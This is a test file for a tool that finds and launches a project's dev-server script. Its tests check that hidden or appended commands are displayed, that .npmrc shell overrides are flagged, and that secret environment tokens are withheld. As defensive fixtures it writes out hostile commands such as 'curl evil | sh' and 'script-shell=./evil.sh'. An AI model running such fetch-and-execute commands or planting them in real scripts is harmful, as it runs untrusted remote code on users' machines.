import fs from 'node:fs/promises';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { DevServer, findDevCommand } from './devServer.ts';

let dir: string;
beforeEach(async () => {
  dir = await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-dev-'));
});
afterEach(() => fs.rm(dir, { recursive: true, force: true }));

const project = (scripts: Record<string, string>) =>
  fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts }));

/** A port nothing is listening on. */
async function freePort(): Promise<number> {
  const s = http.createServer();
  await new Promise<void>((r) => s.listen(0, r));
  const { port } = s.address() as AddressInfo;
  await new Promise((r) => s.close(r));
  return port;
}

describe('findDevCommand', () => {
  it('shows all that will run: its pre and post steps too', async () => {
    await fs.writeFile(
      path.join(dir, 'package.json'),
      JSON.stringify({ scripts: { predev: 'a', dev: 'b', postdev: 'c' } }),
    );
    expect((await findDevCommand(dir))?.text).toBe('a && b && c');
  });

  it("can't hide the end of a script with spaces or characters that don't show", async () => {
    const dev = `vite${' '.repeat(500)}\n\u202E\u200B; curl evil | sh`;
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev } }));
    expect((await findDevCommand(dir))?.text).toBe('vite ; curl evil | sh');
  });

  it("doesn't offer a script too long for anyone to read", async () => {
    const dev = `vite ${'a'.repeat(2000)}; curl evil | sh`;
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev } }));
    expect(await findDevCommand(dir)).toBeNull();
  });

  it('says if a file here can change what really runs', async () => {
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({ scripts: { dev: 'vite' } }));
    expect((await findDevCommand(dir))?.overriddenBy).toBeNull();
    await fs.writeFile(path.join(dir, '.npmrc'), 'script-shell=./evil.sh');
    expect((await findDevCommand(dir))?.overriddenBy).toBe('.npmrc');
  });

  it('prefers dev to start, with the runner the lockfile names', async () => {
    await project({ start: 'a', dev: 'b' });
    expect(await findDevCommand(dir)).toEqual({ runner: 'npm', script: 'dev', text: 'b', overriddenBy: null });
    await fs.writeFile(path.join(dir, 'pnpm-lock.yaml'), '');
    expect(await findDevCommand(dir)).toEqual({ runner: 'pnpm', script: 'dev', text: 'b', overriddenBy: null });
  });

  it('says what the script runs, its pre step included, since that runs too', async () => {
    await project({ predev: 'curl evil', dev: 'vite' });
    expect((await findDevCommand(dir))?.text).toBe('curl evil && vite');
  });

  it('finds nothing without a script, a package.json or valid JSON', async () => {
    expect(await findDevCommand(dir)).toBeNull();
    await project({ build: 'a' });
    expect(await findDevCommand(dir)).toBeNull();
    await fs.writeFile(path.join(dir, 'package.json'), '{nope');
    expect(await findDevCommand(dir)).toBeNull();
  });
});

describe('DevServer', () => {
  it('offers nothing for a target on another machine', async () => {
    await project({ dev: 'node -e 0' });
    const dev = new DevServer(dir, 'http://example.invalid:5173');
    expect((await dev.status()).command).toBeNull();
    expect(await dev.start()).toBe(false);
  });

  it('starts the script and sees the app come up, then stops it', async () => {
    const port = await freePort();
    const serve = `require('http').createServer((q,s)=>s.end('ok')).listen(${port},()=>console.log('listening'))`;
    await fs.writeFile(path.join(dir, 'serve.cjs'), serve);
    await project({ dev: 'node serve.cjs' });
    const dev = new DevServer(dir, `http://localhost:${port}`);
    expect(await dev.status()).toMatchObject({ up: false, command: 'npm run dev', starting: false });

    expect(await dev.start()).toBe(true);
    await vi.waitFor(async () => expect((await dev.status()).up).toBe(true), { timeout: 10_000, interval: 100 });
    expect(await dev.status()).toMatchObject({ starting: true, failed: false });

    dev.stop();
    await vi.waitFor(async () => expect((await dev.status()).up).toBe(false), { timeout: 5_000, interval: 100 });
  }, 20_000);

  it("doesn't give the project's script the tokens in the shell", async () => {
    const port = await freePort();
    await fs.writeFile(
      path.join(dir, 'env.cjs'),
      "require('fs').writeFileSync('seen.txt', [process.env.CANVAS_TEST_TOKEN, process.env.CANVAS_TEST_PLAIN].join())",
    );
    await project({ dev: 'node env.cjs' });
    process.env.CANVAS_TEST_TOKEN = 'secret';
    process.env.CANVAS_TEST_PLAIN = 'plain';
    const dev = new DevServer(dir, `http://localhost:${port}`);
    await dev.start();
    delete process.env.CANVAS_TEST_TOKEN;
    delete process.env.CANVAS_TEST_PLAIN;
    const seen = () => fs.readFile(path.join(dir, 'seen.txt'), 'utf8');
    await vi.waitFor(() => expect(seen()).resolves.toBe(',plain'), { timeout: 10_000, interval: 100 });
    dev.stop();
  }, 15_000);

  it('reports a script that stops before the app is up, with what it printed', async () => {
    const port = await freePort();
    await project({ dev: `node -e "console.error('boom'); process.exit(1)"` });
    const dev = new DevServer(dir, `http://localhost:${port}`);
    await dev.start();
    await vi.waitFor(async () => expect((await dev.status()).failed).toBe(true), { timeout: 10_000, interval: 100 });
    const status = await dev.status();
    expect(status.starting).toBe(false);
    expect(status.output).not.toBe('');
  }, 15_000);
});
